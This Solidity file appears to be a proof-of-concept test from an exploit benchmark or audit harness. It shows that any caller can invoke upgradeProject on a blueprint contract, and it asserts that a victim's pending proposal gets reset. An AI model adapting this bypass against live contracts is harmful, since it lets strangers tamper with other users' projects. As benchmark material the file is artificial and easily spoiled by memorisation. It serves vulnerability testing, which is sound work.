// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_270_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        bytes32 pid = keccak256("victim-project-1");
        string memory recParam = "base64RecParam";
        string memory serverURL = "https://example.com";

        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(pid, recParam, serverURL);

        (, bytes32 reqPropBefore, ) = blueprint.getProjectInfo(pid);
        assertTrue(reqPropBefore != bytes32(0), "proposal not set");

        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("anyoneCanUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, bytes32 reqPropAfter, ) = blueprint.getProjectInfo(pid);
        assertEq(reqPropAfter, bytes32(0), "proposal not reset");
    }
}
